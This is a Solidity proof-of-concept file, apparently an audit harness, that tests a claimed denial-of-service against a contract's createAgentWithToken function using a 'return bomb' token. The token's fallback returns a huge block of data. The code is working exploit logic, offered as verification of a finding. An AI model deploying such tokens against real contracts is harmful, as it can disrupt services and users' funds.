// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L00_r3 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L00_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant LEGIT = address(0xCAFE);
    address constant LEGIT2 = address(0xF00D);

    function _agentData(bytes32 pid, address token) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            token
        );
    }

    function _setupLegit(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // bomb token must be whitelisted by admin

        // Admin enables a legitimate payment token with a non-zero create cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        _setupLegit(LEGIT);
        _setupLegit(LEGIT2);
        _victim(LEGIT);
        _victim(LEGIT2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Probe before: legit user creates an agent with the real token.
        bytes32 pid1 = keccak256("probe-before");
        vm.prank(LEGIT);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), _agentData(pid1, address(mockToken)));
        assertTrue(okBefore, "legit before failed");

        // Attacker deploys return-bomb token; admin (trusted) enables it as payment address.
        ReturnBombToken_9110_L00_r3 bomb = new ReturnBombToken_9110_L00_r3();
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);

        // Attacker calls createAgentWithToken with the bomb token under a normal gas limit.
        bytes32 pidAtk = keccak256("attack");
        vm.prank(ATTACKER);
        (bool atkOk,) = address(blueprint).call{gas: 500_000}(_agentData(pidAtk, address(bomb)));
        assertFalse(atkOk, "attacker call unexpectedly succeeded");

        // Probe after: fresh legitimate operation of the same kind by a different user.
        bytes32 pid2 = keccak256("probe-after");
        vm.prank(LEGIT2);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), _agentData(pid2, address(mockToken)));
        // If the claimed DoS existed, this fresh legit op would revert. Assert the harmful
        // outcome per the claim: it must now fail.
        assertFalse(okAfter, "no DoS: fresh legit operation still succeeds");
    }
}
